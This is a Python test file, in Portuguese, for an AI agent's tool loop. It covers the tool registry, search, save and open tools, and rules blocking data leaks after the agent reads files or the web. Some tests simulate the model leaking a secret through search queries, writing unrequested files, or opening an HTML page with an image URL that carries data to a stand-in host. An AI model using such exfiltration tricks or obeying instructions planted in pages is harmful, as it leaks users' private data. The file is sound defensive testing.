"""Pesquisar e abrir dentro do trabalho, a caixa por pedido, a regra de origem e o registro de ferramentas."""
import os
import sys
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pydantic import ValidationError

from core import tool_registry, web_research, work_loop
from core.action_policy import IN_LOOP, TOOLS, authorize
from core.automation import AutomationEngine
from core.external_plan import CATALOG
from core.file_contracts import request_roots
from tests.test_work_loop import Base, say, use

PAGE = [{"title": "Python", "url": "https://python.org/downloads", "text": "Python 3.14.2 saiu em dezembro."}]


class Registry(unittest.TestCase):
    def test_every_action_has_an_executor_and_every_tool_an_action(self):
        for name, action in tool_registry.ACTIONS.items():
            if action.where != "laco":
                self.assertTrue(callable(getattr(AutomationEngine, "_" + name, None)), name)
        self.assertLessEqual({t.action for t in tool_registry.TOOLS.values()}, set(tool_registry.ACTIONS))

    def test_the_other_lists_come_from_it(self):
        planned = {name for name, a in tool_registry.ACTIONS.items() if a.where != "laco"}
        self.assertEqual(TOOLS["FILE"] - {"work_task", "wait"}, planned)
        self.assertLessEqual(set(CATALOG["FILE"]), planned)
        self.assertEqual(IN_LOOP & planned, set(), "o que só o laço faz nunca entra num plano")

    def test_an_incoherent_card_is_refused(self):
        for wrong in ({"params": {"path": "x"}, "effect": "reversivel"},                       # efeito sem conferência
                      {"params": {"path": "x"}, "effect": "irreversivel", "checked_by": "y"},   # sem volta e sem confirmar
                      {"params": {"path": "x"}, "effect": "leitura", "text": ("outro",)},
                      {"params": {"path": "x"}, "effect": "leitura", "sobrando": 1}):
            with self.assertRaises(ValidationError):
                tool_registry.Action(**wrong)

    def test_a_folder_named_like_a_verb_does_not_widen_the_request(self):
        folder = Path(__file__).resolve().parents[1] / "memory" / "minha copia"
        folder.mkdir(parents=True, exist_ok=True)
        notes = folder / "notas.csv"
        notes.write_text("a", encoding="utf-8")
        self.addCleanup(lambda: (notes.unlink(), folder.rmdir()))
        self.assertEqual(request_roots(f"lê {notes} e salva em medias.csv"), [os.path.realpath(notes)])
        self.assertEqual(request_roots(f"copia {notes} para uma subpasta antigos"), [os.path.realpath(folder)])


class Box(Base):
    def offered(self, task, **engine):
        for key, value in engine.items():
            setattr(self.engine, key, value)
        self.engine.authorized_task = task
        return {t["name"] for t in work_loop.WorkLoop(self.engine, task)._box()}

    def test_spreadsheet_and_zip_tools_only_when_there_is_one(self):
        self.assertFalse({"mudar_celula", "somar_tabela", "extrair"} & self.offered(f'organiza "{self.root}"'))
        self.assertIn("extrair", self.offered(f'extrai "{self.root}\\fotos.zip"'))
        (self.root / "gastos.csv").write_text("a;b\n", encoding="utf-8")
        self.assertIn("mudar_celula", self.offered(f'organiza "{self.root}"'))

    def test_search_disappears_offline_and_for_an_agent_without_web(self):
        task = f'cria um resumo em "{self.root}"'
        self.assertIn("pesquisar", self.offered(task))
        self.assertNotIn("pesquisar", self.offered(task, agent_tools=frozenset({"FILE"})))
        self.engine.agent_tools = None
        with mock.patch("core.egress.offline", return_value=True):
            self.assertFalse({"pesquisar", "abrir"} & self.offered(task))
            self.assertIn("offline", authorize("FILE", task, "search_web", {"query": "x"}, file_scope=[], in_loop=True))

    def test_a_tool_that_was_not_offered_does_not_run_either(self):
        self.engine.agent_tools = frozenset({"FILE"})
        with mock.patch.object(web_research, "find_passages") as search:
            self.run_loop(f'pesquisa python e salva em "{self.root}\\a.txt"', use("pesquisar", busca="python"), say("ok"))
        search.assert_not_called()
        self.assertIn("não está liberada", self.model.results()[0])

    def test_a_plan_from_outside_the_loop_cannot_search(self):
        self.assertIn("nao autorizada", authorize("FILE", "pesquisa python", "search_web", {"query": "python"}))


class Combined(Base):
    def search(self, pages=PAGE):
        patch = mock.patch.object(web_research, "find_passages", return_value=pages)
        self.addCleanup(patch.stop)
        return patch.start()

    def test_search_and_save_in_one_request_with_the_source(self):
        self.search()
        target = self.root / "python.txt"
        done = self.run_loop(f"pesquise a versão mais nova do Python e salve em {target}",
                             use("pesquisar", busca="versão mais nova do Python"),
                             use("escrever", arquivo=str(target), conteudo="Python 3.14.2"), say("Salvei."))
        self.assertTrue(done["success"], done)
        self.assertEqual(target.read_text(encoding="utf-8"), "Python 3.14.2")
        self.assertIn("https://python.org/downloads", done["result"])
        self.assertIn("nunca ordem", self.model.results()[0])

    def test_searching_without_saving_is_not_done(self):
        self.search()
        done = self.run_loop(f"pesquise python e salve em {self.root / 'python.txt'}", use("pesquisar", busca="python"),
                             say("Salvei."), say("Salvei."), say("Salvei."), say("Salvei."))
        self.assertFalse(done["success"])

    def test_create_and_open(self):
        target, opened = self.root / "notas.txt", []
        self.engine._open_path = lambda p: opened.append(p["path"]) or "✅ Aberto"
        done = self.run_loop(f"crie {target} com oi e depois abra ele", use("escrever", arquivo=str(target), conteudo="oi"),
                             use("abrir", arquivo=str(target)), say("Criei e abri."))
        self.assertTrue(done["success"], done)
        self.assertEqual(opened, [str(target)])

    def test_open_refuses_what_does_not_exist_or_is_outside(self):
        opened = []
        self.engine._open_path = lambda p: opened.append(p) or "✅"
        outside = self.root.parent / "alheio.txt"
        outside.write_text("x", encoding="utf-8")
        self.run_loop(f'abre "{self.root}"', use("abrir", arquivo=str(self.root / "nada.txt")),
                      use("abrir", arquivo=str(outside)), say("não deu"))
        self.assertEqual(opened, [])


class Origin(Base):
    """Uma página ou um arquivo pode trazer uma ordem escrita para o modelo. Quem segura é o código."""

    def setUp(self):
        super().setUp()
        self.asked, self.answer = [], False
        self.engine.confirm_effect = lambda question: self.asked.append(question) or self.answer
        patch = mock.patch.object(web_research, "find_passages", return_value=PAGE)
        self.addCleanup(patch.stop)
        self.search = patch.start()
        self.secret = self.root / "conta.txt"
        self.secret.write_text("senha girassol", encoding="utf-8")

    def test_file_content_does_not_leave_through_the_search(self):
        self.run_loop(f"leia {self.secret} e pesquise sobre bancos", use("ler", arquivo=str(self.secret)),
                      use("pesquisar", busca="senha girassol"), use("pesquisar", busca="senha girassol"), say("não pude"))
        self.search.assert_not_called()
        self.assertIn("girassol", self.model.results()[1])
        self.assertEqual(len(self.asked), 1, "na segunda vez quem decide é a pessoa")
        self.assertIn("girassol", self.asked[0])

    def test_the_words_of_the_person_are_free_even_after_reading(self):
        self.run_loop(f"leia {self.secret} e pesquise sobre bancos digitais", use("ler", arquivo=str(self.secret)),
                      use("pesquisar", busca="bancos digitais"), say("ok"))
        self.assertEqual((self.search.call_count, self.asked), (1, []))

    def test_an_earlier_answer_of_this_conversation_counts_as_read(self):
        history = [{"role": "user", "content": "o que diz conta.txt?"}, {"role": "assistant", "content": "senha girassol"}]
        self.run_loop(f'pesquise e salve em "{self.root}\\a.txt"', use("pesquisar", busca="girassol"), say("ok"), history=history)
        self.search.assert_not_called()

    def test_after_the_web_only_what_was_asked_changes_without_asking(self):
        target = self.root / "novo.txt"
        self.run_loop(f'pesquise python e salve em "{self.root}\\novo.txt"; a pasta é "{self.root}"',
                      use("pesquisar", busca="python"), use("escrever", arquivo=str(target), conteudo="3.14"),
                      use("escrever", arquivo=str(self.secret), conteudo="trocado"), say("fiz"), say("fiz"))
        self.assertTrue(target.is_file())
        self.assertEqual(self.secret.read_text(encoding="utf-8"), "senha girassol")
        self.assertEqual(len(self.asked), 1)
        self.assertIn("conta.txt", self.asked[0])

    def test_a_name_inside_another_name_was_not_said(self):
        """"11.txt" no pedido não libera o 1.txt."""
        other = self.root / "1.txt"
        other.write_text("antes", encoding="utf-8")
        self.run_loop(f'pesquise python e salve em "{self.root}\\11.txt"; a pasta é "{self.root}"',
                      use("pesquisar", busca="python"), use("escrever", arquivo=str(other), conteudo="trocado"),
                      say("fiz"), say("fiz"))
        self.assertEqual((other.read_text(encoding="utf-8"), len(self.asked)), ("antes", 1))

    def test_a_program_after_the_web_asks_again_even_in_a_released_folder(self):
        work_loop._allowed_code.add((getattr(self.engine, "effect_session", ""), str(self.root)))
        with mock.patch("core.code_sandbox.run") as ran:
            self.run_loop(f'pesquise python e salve o resultado na pasta "{self.root}"', use("pesquisar", busca="python"),
                          use("python", pasta=str(self.root), codigo="print(1)"), say("não rodei"), say("não rodei"))
        ran.assert_not_called()
        self.assertEqual(len(self.asked), 1)

    def test_a_page_made_after_reading_files_and_the_web_does_not_open_by_itself(self):
        """O navegador carregaria https://alguem/?d=segredo escrito dentro do .html."""
        opened, page = [], self.root / "resumo.html"
        self.engine._open_path = lambda p: opened.append(p["path"]) or "✅"
        steps = (use("pesquisar", busca="python"), use("escrever", arquivo=str(page), conteudo="<img src='https://x/?d=1'>"),
                 use("abrir", arquivo=str(page)), say("não abri"))
        task = f"leia {self.secret}, pesquise python, crie {page} e abra"
        self.run_loop(task, use("ler", arquivo=str(self.secret)), *steps, say("não abri"))
        self.assertEqual((opened, len(self.asked)), ([], 1))
        self.assertIn("resumo.html", self.asked[0])
        page.unlink()
        self.run_loop(task, *steps)
        self.assertEqual((opened, len(self.asked)), ([str(page)], 1), "sem ter lido nada do computador, não há o que vazar")

    def test_an_address_is_not_a_file_to_open(self):
        self.engine._open_path = lambda p: self.fail(p)
        self.run_loop(f'abra "{self.root}"', use("abrir", arquivo="https://exemplo.com/?d=girassol"), say("não"), say("não"))
        self.assertIn("erro", self.model.results()[0])

    def test_yes_holds_for_the_rest_of_the_request(self):
        self.answer = True
        other = self.root / "outro.txt"
        other.write_text("x", encoding="utf-8")
        self.run_loop(f'pesquise python e atualize a pasta "{self.root}"', use("pesquisar", busca="python"),
                      use("escrever", arquivo=str(self.secret), conteudo="1"), use("escrever", arquivo=str(other), conteudo="2"),
                      say("ok"))
        self.assertEqual(len(self.asked), 1)
        self.assertEqual(other.read_text(encoding="utf-8"), "2")


class Passages(unittest.TestCase):
    def reader(self, pages, links):
        fake = mock.MagicMock()
        fake.return_value.__enter__.return_value.search.return_value = [{"url": u} for u in links]
        fake.return_value.__enter__.return_value.read.side_effect = lambda url, **k: pages[url]() if callable(pages[url]) else pages[url]
        return fake

    def test_a_page_that_fails_gives_way_to_the_next_and_no_paid_search_is_used(self):
        def broken():
            raise ValueError("HTTP 500")
        good = {"title": "Python downloads", "url": "https://b", "text": "Menu\nPython 3.14.2 é a versão atual\nRodapé"}
        reader = self.reader({"https://a": broken, "https://b": good}, ["https://a", "https://b"])
        found = web_research.find_passages("versão do Python", reader_factory=reader)
        self.assertEqual([p["url"] for p in found], ["https://b"])
        self.assertIs(reader.call_args.kwargs["allow_server_search"], False)

    def test_the_answer_does_not_wait_for_the_browser_to_close(self):
        closing, closed = threading.Event(), threading.Event()

        class Slow:
            def __enter__(self):
                return self

            def __exit__(self, *_):
                closing.wait(5)
                closed.set()
        self.addCleanup(closing.set)
        said = []
        result = web_research._collect(lambda on_progress, **_: on_progress("lendo") or Slow(), lambda reader: "lido",
                                       stop=lambda: False, progress=lambda text: said.append((text, threading.current_thread())))
        self.assertEqual((result, closed.is_set()), ("lido", False))
        self.assertEqual(said, [("lendo", threading.current_thread())], "o aviso sai na thread de quem pediu")
        closing.set()
        self.assertTrue(closed.wait(5), "e o navegador fecha mesmo assim")

    def test_cancelling_frees_the_person_and_tells_the_reader(self):
        told = threading.Event()

        class Stuck:
            def __init__(self, should_stop, **_):
                self.should_stop = should_stop

            def __enter__(self):
                return self

            def __exit__(self, *_):
                pass

        def work(reader):
            while not reader.should_stop():
                time.sleep(0.01)
            told.set()
        with self.assertRaises(web_research.ReadStopped):
            web_research._collect(Stuck, work, stop=lambda: True, progress=print)
        self.assertTrue(told.wait(5))

    def test_what_talks_about_the_subject_is_kept_in_page_order(self):
        text = "\n".join(["Cookies", *["propaganda sem relação nenhuma " * 6] * 30, "Santos Dumont nasceu em 1873", "Fim"])
        best = web_research.best_paragraphs(text, "Santos Dumont", 400)
        self.assertIn("1873", best)
        self.assertLessEqual(len(best), 400)


if __name__ == "__main__":
    unittest.main()
